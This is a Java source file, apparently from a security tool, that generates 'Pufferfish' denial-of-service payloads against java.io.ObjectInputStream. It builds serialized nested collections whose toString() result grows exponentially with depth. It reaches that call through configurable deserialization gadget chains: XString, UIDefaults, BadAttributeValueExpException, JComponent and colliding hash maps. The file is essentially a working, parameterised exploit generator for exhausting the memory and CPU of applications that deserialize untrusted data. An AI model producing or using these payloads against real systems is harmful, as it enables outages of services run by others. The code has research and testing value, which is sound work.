package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.BitSet;
import java.util.Collection;
import java.util.Collections;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/**
 * Pufferfish (Dietrich et al., ECOOP 2017) for java.io.ObjectInputStream.
 *
 * The graph is the one of SerialDOS: `depth` levels of `width` nodes, every node of a level
 * containing every node of the next level. Here the child-recursive method is toString(),
 * which returns a string that holds the text of every path, so the computation consumes
 * memory as well as time (it is resource-monotonic).
 *
 * The payload reaches the top node's toString() through a trampoline. A trampoline is named by the
 * method it reaches on the node: here that method is always toString(), the child-recursive method
 * the technique needs. The `trampoline` parameter is a chain of `method:gadget` links, written
 * primary first:
 *
 * - The first link is the required `tostring` link, the gadget whose reached method is toString():
 *   `xstring` and `xstringforfsb` (an object whose equals() converts the other object), `uidefaults`
 *   (a map whose get() converts an absent key), or `badattribute` (a readObject that converts a field
 *   directly). Omitting the gadget (`tostring`) uses `xstring`.
 * - A `tostring` link other than `badattribute` is reached by one `equals` trigger link that calls it:
 *   `hashmap`, `hashtable` and `concurrenthashmap` compare two colliding maps and hash the top node
 *   first; `jcomponent` compares by equals() without hashing. Omitting the trigger uses `jcomponent`.
 *   `badattribute` reaches toString() on its own and takes no trigger link.
 *
 * The chain must begin with a `tostring` link, because toString() is the method the technique needs;
 * a chain that names only a trigger (for example `equals:hashmap`) is a usage error. The classes
 * follow the GadgetBuilder catalog of toString trampolines and equality trampolines.
 */
final class Pufferfish implements Technique {
    static final String[] NODES = {
        "arraydeque", "arraylist", "linkedlist", "vector", "copyonwritearraylist", "hashset", "linkedhashset"};
    static final String[] MARKERS = {"all", "needed"};
    static final String[] LEAVES = {"none", "string", "bitset"};

    static final String XSTRING = "com.sun.org.apache.xpath.internal.objects.XString";
    static final String XSTRINGFORFSB = "com.sun.org.apache.xpath.internal.objects.XStringForFSB";
    static final String TEXTMAP = "javax.swing.UIDefaults$TextAndMnemonicHashMap";

    /** The method of the required first link of the chain (the child-recursive method). */
    static final String TOSTRING = "tostring";
    /** The method of a trigger link. */
    static final String EQUALS = "equals";

    static final String DEFAULT_TOSTRING = "xstring";
    static final String DEFAULT_TRIGGER = "jcomponent";
    static final String DEFAULT_TRAMPOLINE = TOSTRING;

    /** The `tostring` gadgets (classes whose reached method is toString()), in the order they are offered. */
    static final List<Terminal> TERMINALS = Arrays.asList(
            new XStringTerminal("xstring", XSTRING),
            new XStringTerminal("xstringforfsb", XSTRINGFORFSB),
            new UIDefaultsTerminal(),
            new BadAttributeTerminal());

    /** The `equals` trigger gadgets (classes that call a tostring gadget), in the order they are offered. */
    static final List<Trigger> TRIGGERS = Arrays.asList(
            new JComponentTrigger(),
            new MapTrigger("hashmap"),
            new MapTrigger("hashtable"),
            new MapTrigger("concurrenthashmap"));

    @Override
    public String id() {
        return "java/jdk/pufferfish";
    }

    @Override
    public String summary() {
        return "Nested collections whose toString() result grows exponentially with depth (memory and CPU)";
    }

    @Override
    public String doc() {
        return "docs/techniques/pufferfish/java/jdk.md";
    }

    @Override
    public List<Param> params() {
        return Arrays.asList(
                Param.integer("depth", 40, 1, 10000, "Number of levels of nodes"),
                Param.integer("width", 2, 2, 64, "Number of nodes per level; each contains all nodes of the next level"),
                Param.choice("node", "arraydeque", NODES, "Collection class of the nodes"),
                Param.string("trampoline", DEFAULT_TRAMPOLINE, trampolineDescription()),
                Param.choice("marker", "all", MARKERS,
                        "all: a string in every node but the first of each level; needed: only in nodes whose"
                                + " parents are sets, which would otherwise keep one of the equal nodes"),
                Param.choice("leaf", "none", LEAVES,
                        "Object that every node of the last level also contains, one for all of them: none; string: a"
                                + " string of `size` characters; bitset: a BitSet whose bits are all set"),
                Param.integer("size", 10_000, 1, 100_000_000, "Size of the leaf in bytes; no effect with leaf=none"));
    }

    @Override
    @SuppressWarnings({"rawtypes", "unchecked"})
    public byte[] generate(Map<String, Object> params) throws Exception {
        long depth = (Long) params.get("depth");
        int width = ((Long) params.get("width")).intValue();
        String node = (String) params.get("node");
        Chain chain = parseChain((String) params.get("trampoline"));
        boolean allMarkers = params.get("marker").equals("all");
        Object leaf = newLeaf((String) params.get("leaf"), ((Long) params.get("size")).intValue());

        // The top node is the object whose toString() the trampoline reaches. It is built empty,
        // the trampoline is built around it, and the levels are added to it afterwards, so that
        // building the trampoline stays cheap.
        Collection top = newNode(node);
        Object root;
        final Collection placeholder;
        if (chain.trigger != null) {
            // A trigger that reaches toString() while it is written holds a placeholder in place of
            // the top node, and the stream writes the top node in its place (replaceObject below).
            placeholder = chain.trigger.placeholderAtWrite() ? newNode(node) : top;
            root = chain.trigger.build(chain.terminal.pair(placeholder));
        } else {
            // A self-triggering tostring gadget (badattribute) holds the top node directly.
            placeholder = top;
            root = chain.terminal.standalone(top);
        }

        List<Collection> parents = Collections.singletonList(top);
        for (long level = 0; level < depth; level++) {
            boolean hashedParent = SerialDos.isSetOrMap(node);
            List<Collection> nodes = new ArrayList<Collection>(width);
            for (int i = 0; i < width; i++) {
                Collection n = newNode(node);
                if (i > 0 && (allMarkers || hashedParent)) n.add(String.valueOf(i));
                // One object shared by the last level: the stream holds it once, toString() repeats it per path.
                if (leaf != null && level == depth - 1) n.add(leaf);
                nodes.add(n);
            }
            for (Collection parent : parents) parent.addAll(nodes);
            parents = nodes;
        }

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        final Collection replacement = top;
        ObjectOutputStream out = new ObjectOutputStream(bytes) {
            {
                enableReplaceObject(true);
            }

            @Override
            protected Object replaceObject(Object obj) {
                return obj == placeholder ? replacement : obj;
            }
        };
        out.writeObject(root);
        out.close();
        return bytes.toByteArray();
    }

    @SuppressWarnings("rawtypes")
    static Collection newNode(String kind) {
        if (kind.equals("arraydeque")) return new ArrayDeque();
        return SerialDos.newNode(kind);
    }

    /** The object shared by the last level: about `size` bytes in the stream, or null for none. */
    static Object newLeaf(String kind, int size) {
        if (kind.equals("none")) return null;
        if (kind.equals("string")) {
            char[] chars = new char[size];
            Arrays.fill(chars, 'x');
            return new String(chars);
        }
        // BitSet.toString() lists the index of every set bit, so its result is much longer than the bits.
        BitSet bits = new BitSet();
        bits.set(0, size * 8);
        return bits;
    }

    // ---- the trampoline chain -----------------------------------------------------------------

    /** A resolved chain: the required tostring gadget and the trigger that calls it (null for badattribute). */
    static final class Chain {
        final Terminal terminal;
        final Trigger trigger;

        Chain(Terminal terminal, Trigger trigger) {
            this.terminal = terminal;
            this.trigger = trigger;
        }
    }

    /**
     * Parses and validates the `trampoline` chain. The first link must name the `tostring` method;
     * a trigger link is required for every tostring gadget but badattribute, and forbidden for it.
     */
    static Chain parseChain(String spec) throws Main.Failure {
        String[] links = spec.split(",", -1);
        String[] first = splitLink(links[0]);
        if (!first[0].equals(TOSTRING)) {
            throw usage("the chain must begin with a " + TOSTRING + " link (pufferfish reaches the node's"
                    + " toString()), got '" + links[0] + "'");
        }
        Terminal terminal = terminal(first[1] != null ? first[1] : DEFAULT_TOSTRING);

        if (!terminal.needsTrigger()) {
            if (links.length > 1) {
                throw usage("the " + terminal.name() + " trampoline reaches toString() on its own; it takes no"
                        + " trigger link, got '" + spec + "'");
            }
            return new Chain(terminal, null);
        }
        if (links.length > 2) {
            throw usage("a chain has at most one trigger link after " + TOSTRING + ", got '" + spec + "'");
        }
        String triggerGadget = DEFAULT_TRIGGER;
        if (links.length == 2) {
            String[] second = splitLink(links[1]);
            if (!second[0].equals(EQUALS)) {
                throw usage("the trigger link must name the " + EQUALS + " method, got '" + links[1] + "'");
            }
            if (second[1] != null) triggerGadget = second[1];
        }
        return new Chain(terminal, trigger(triggerGadget));
    }

    /** Splits a `method` or `method:gadget` link into {method, gadget-or-null}. */
    static String[] splitLink(String link) throws Main.Failure {
        int colon = link.indexOf(':');
        if (colon < 0) {
            if (link.isEmpty()) throw usage("a chain link is empty");
            return new String[] {link, null};
        }
        if (link.indexOf(':', colon + 1) >= 0) throw usage("a chain link has more than one ':': '" + link + "'");
        String method = link.substring(0, colon);
        String gadget = link.substring(colon + 1);
        if (method.isEmpty() || gadget.isEmpty()) throw usage("a chain link is malformed: '" + link + "'");
        return new String[] {method, gadget};
    }

    static Terminal terminal(String gadget) throws Main.Failure {
        for (Terminal t : TERMINALS) if (t.name().equals(gadget)) return t;
        throw usage("unknown " + TOSTRING + " gadget '" + gadget + "' (one of " + join(names(TERMINALS)) + ")");
    }

    static Trigger trigger(String gadget) throws Main.Failure {
        for (Trigger t : TRIGGERS) if (t.name().equals(gadget)) return t;
        throw usage("unknown " + EQUALS + " gadget '" + gadget + "' (one of " + join(names(TRIGGERS)) + ")");
    }

    static Main.Failure usage(String message) {
        return new Main.Failure(Main.EXIT_USAGE, "parameter trampoline: " + message);
    }

    /** The help text for the `trampoline` parameter, built from the catalog. */
    static String trampolineDescription() {
        return "Chain that reaches the top node's toString(), as comma-separated method:gadget links,"
                + " primary first. The first link is " + TOSTRING + " (required): " + describe(TERMINALS)
                + "; omit the gadget (" + TOSTRING + ") to use " + DEFAULT_TOSTRING + ". A " + TOSTRING
                + " link other than badattribute is reached by one " + EQUALS + " trigger link ("
                + join(names(TRIGGERS)) + "; default " + DEFAULT_TRIGGER + "): " + describe(TRIGGERS)
                + ". Examples: " + TOSTRING + "; " + TOSTRING + ":uidefaults," + EQUALS + ":hashmap"
                + "; " + TOSTRING + ":badattribute.";
    }

    // ---- helpers over the catalog lists -------------------------------------------------------

    static String[] names(List<? extends Named> items) {
        String[] out = new String[items.size()];
        for (int i = 0; i < out.length; i++) out[i] = items.get(i).name();
        return out;
    }

    static String join(String[] items) {
        StringBuilder b = new StringBuilder();
        for (String s : items) {
            if (b.length() > 0) b.append(", ");
            b.append(s);
        }
        return b.toString();
    }

    static String describe(List<? extends Named> items) {
        StringBuilder b = new StringBuilder();
        for (Named n : items) {
            if (b.length() > 0) b.append("; ");
            b.append(n.name()).append(": ").append(n.describe());
        }
        return b.toString();
    }

    interface Named {
        String name();

        String describe();
    }

    // ---- reflection helpers -------------------------------------------------------------------

    /** An XString of the java.xml module; the jar's manifest exports its package (Add-Exports). */
    static Object newXString() throws Exception {
        return Class.forName(XSTRING).getConstructor(String.class).newInstance("");
    }

    /**
     * An XStringForFSB with its string cache set directly. It has no constructor that takes a
     * string, so it is allocated without a constructor and its `m_strCache` field is set (the
     * manifest opens the java.xml package). Its equals() returns `str().equals(obj.toString())`.
     */
    static Object newXStringForFSB() throws Exception {
        Class<?> c = Class.forName(XSTRINGFORFSB);
        Object x = allocateWithoutConstructor(c);
        Field cache = c.getDeclaredField("m_strCache");
        cache.setAccessible(true);
        cache.set(x, "");
        return x;
    }

    /** A UIDefaults$TextAndMnemonicHashMap with one entry (the manifest opens the java.desktop package). */
    @SuppressWarnings({"rawtypes", "unchecked"})
    static Map newTextMap() throws Exception {
        Class<?> c = Class.forName(TEXTMAP);
        Constructor<?> ctor = c.getDeclaredConstructor();
        ctor.setAccessible(true);
        Map m = (Map) ctor.newInstance();
        m.put("x", "y");
        return m;
    }

    /** Allocate an instance without running a constructor, through the stable jdk.unsupported API. */
    static Object allocateWithoutConstructor(Class<?> c) throws Exception {
        Class<?> rf = Class.forName("sun.reflect.ReflectionFactory");
        Object factory = rf.getMethod("getReflectionFactory").invoke(null);
        Constructor<?> objectCtor = Object.class.getDeclaredConstructor();
        Constructor<?> ctor = (Constructor<?>) rf
                .getMethod("newConstructorForSerialization", Class.class, Constructor.class)
                .invoke(factory, c, objectCtor);
        return ctor.newInstance();
    }

    /**
     * Put two maps whose hash codes collide into a hash table, so that rebuilding it compares them
     * with equals(). The receiver of that comparison must be the map whose first value triggers the
     * chain to toString(). HashMap calls added.equals(existing), so the receiver is added second;
     * Hashtable and ConcurrentHashMap call existing.equals(added), so it is added first.
     */
    @SuppressWarnings({"rawtypes", "unchecked"})
    static Map collide(String kind, Map receiver, Map other) {
        Map table;
        if (kind.equals("hashmap")) table = new HashMap();
        else if (kind.equals("hashtable")) table = new Hashtable();
        else if (kind.equals("concurrenthashmap")) table = new ConcurrentHashMap();
        else throw new IllegalArgumentException(kind);
        boolean existingIsReceiver = !kind.equals("hashmap");
        table.put(existingIsReceiver ? receiver : other, "1");
        table.put(existingIsReceiver ? other : receiver, "2");
        return table;
    }

    // ---- tostring gadgets ---------------------------------------------------------------------

    /**
     * A `tostring` gadget: a class whose reached method is the node's toString(). One that needs a
     * trigger returns, from pair(), the pair of objects the trigger compares; the self-triggering
     * badattribute returns, from standalone(), the root object that reaches toString() on its own.
     */
    interface Terminal extends Named {
        /** Whether a trigger must call this gadget (false only for the self-triggering badattribute). */
        boolean needsTrigger();

        /** The pair a trigger compares to reach the node's toString(); comparing pair[0] with pair[1] reaches it. */
        default Object[] pair(Collection node) throws Exception {
            throw new UnsupportedOperationException(name());
        }

        /** The root object that reaches the node's toString() without a trigger. */
        default Object standalone(Collection node) throws Exception {
            throw new UnsupportedOperationException(name());
        }
    }

    /** `xstring` and `xstringforfsb`: an object whose equals() converts the other object to a string. */
    static final class XStringTerminal implements Terminal {
        private final String kind;
        private final String className;

        XStringTerminal(String kind, String className) {
            this.kind = kind;
            this.className = className;
        }

        @Override
        public String name() {
            return kind;
        }

        @Override
        public String describe() {
            return "`" + className + "`.equals() calls the node's toString()";
        }

        @Override
        public boolean needsTrigger() {
            return true;
        }

        @Override
        public Object[] pair(Collection node) throws Exception {
            Object comparer = className.equals(XSTRING) ? newXString() : newXStringForFSB();
            return new Object[] {comparer, node};
        }
    }

    /**
     * `uidefaults`: the node is a key in a plain map, compared against a TextAndMnemonicHashMap,
     * whose get() calls the key's toString() when the key is absent. The lookup hashes the node.
     */
    static final class UIDefaultsTerminal implements Terminal {
        @Override
        public String name() {
            return "uidefaults";
        }

        @Override
        public String describe() {
            return "UIDefaults$TextAndMnemonicHashMap.get() stringifies the node as an absent key";
        }

        @Override
        public boolean needsTrigger() {
            return true;
        }

        @Override
        @SuppressWarnings({"rawtypes", "unchecked"})
        public Object[] pair(Collection node) throws Exception {
            Map mapWithNode = new HashMap();
            mapWithNode.put(node, "v");
            return new Object[] {mapWithNode, newTextMap()};
        }
    }

    /**
     * badattribute: BadAttributeValueExpException.readObject calls val.toString() on a non-string
     * val when no security manager is set, which reaches the top node's toString() directly, without
     * an equality test and without hashing the node. The public constructor converts its argument to
     * a string, so the top node is set into the val field after construction. JDK-8019292 replaced the
     * toString() call with an identity-hash string; on a runtime with that fix (Java 17 and later in
     * testing) val is declared as a String and this gadget is a usage error.
     */
    static final class BadAttributeTerminal implements Terminal {
        @Override
        public String name() {
            return "badattribute";
        }

        @Override
        public String describe() {
            return "BadAttributeValueExpException.readObject() reaches toString() directly, only on a"
                    + " runtime without the JDK-8019292 fix (Java 8, 11)";
        }

        @Override
        public boolean needsTrigger() {
            return false;
        }

        @Override
        public Object standalone(Collection node) throws Exception {
            Class<?> c = Class.forName("javax.management.BadAttributeValueExpException");
            Field val = c.getDeclaredField("val");
            val.setAccessible(true);
            if (!val.getType().isAssignableFrom(node.getClass())) {
                throw new Main.Failure(Main.EXIT_USAGE,
                        "parameter trampoline: the badattribute gadget needs a runtime where"
                                + " BadAttributeValueExpException.val is Object (before the JDK-8019292 fix,"
                                + " such as Java 8 or 11); this runtime declares it as " + val.getType().getName());
            }
            Object exception = c.getConstructor(Object.class).newInstance((Object) null);
            val.set(exception, node);
            return exception;
        }
    }

    // ---- equals triggers ----------------------------------------------------------------------

    /** An `equals` trigger: a class that compares the pair of a tostring gadget, reaching its reached method. */
    interface Trigger extends Named {
        /** Whether the trigger reaches the comparison while it is written, so the node needs a placeholder. */
        boolean placeholderAtWrite();

        /** Build the root object that compares the gadget's pair. */
        Object build(Object[] pair) throws Exception;
    }

    /**
     * jcomponent: JComponent stores its client properties in a javax.swing.ArrayTable, which,
     * while it holds fewer than eight keys, compares a new key with the keys already present by
     * equals() alone, without hashing them. Two client properties are the pair, so no hash code is
     * computed by the table (though `uidefaults` hashes the node in its own get()). JComponent's
     * writeObject looks the properties up the same way, so the node is written through a placeholder.
     */
    static final class JComponentTrigger implements Trigger {
        @Override
        public String name() {
            return "jcomponent";
        }

        @Override
        public String describe() {
            return "ArrayTable.equals(), without hashing";
        }

        @Override
        public boolean placeholderAtWrite() {
            return true;
        }

        @Override
        public Object build(Object[] pair) throws Exception {
            javax.swing.JPanel panel = new javax.swing.JPanel();
            panel.putClientProperty(pair[0], "1");
            panel.putClientProperty(pair[1], "2");
            return panel;
        }
    }

    /**
     * hashmap, hashtable, concurrenthashmap: the trigger is a hash table that holds two maps whose
     * hash codes collide ("yy" and "zZ" have the same hash code), so rebuilding it compares them with
     * AbstractMap.equals. The comparison reaches the gadget's pair. Rebuilding the outer map hashes
     * the two inner maps, whose hash codes include the top node's hash code, so a node with a
     * child-recursive hashCode() runs SerialDOS first; ArrayDeque avoids it.
     */
    static final class MapTrigger implements Trigger {
        private final String kind;

        MapTrigger(String kind) {
            this.kind = kind;
        }

        @Override
        public String name() {
            return kind;
        }

        @Override
        public String describe() {
            return "two colliding maps compared by AbstractMap.equals; hashes the node first";
        }

        @Override
        public boolean placeholderAtWrite() {
            return false;
        }

        @Override
        @SuppressWarnings({"rawtypes", "unchecked"})
        public Object build(Object[] pair) throws Exception {
            HashMap receiver = new HashMap();
            receiver.put("yy", pair[0]);
            receiver.put("zZ", pair[1]);
            HashMap other = new HashMap();
            other.put("yy", pair[1]);
            other.put("zZ", pair[0]);
            return collide(kind, receiver, other);
        }
    }
}
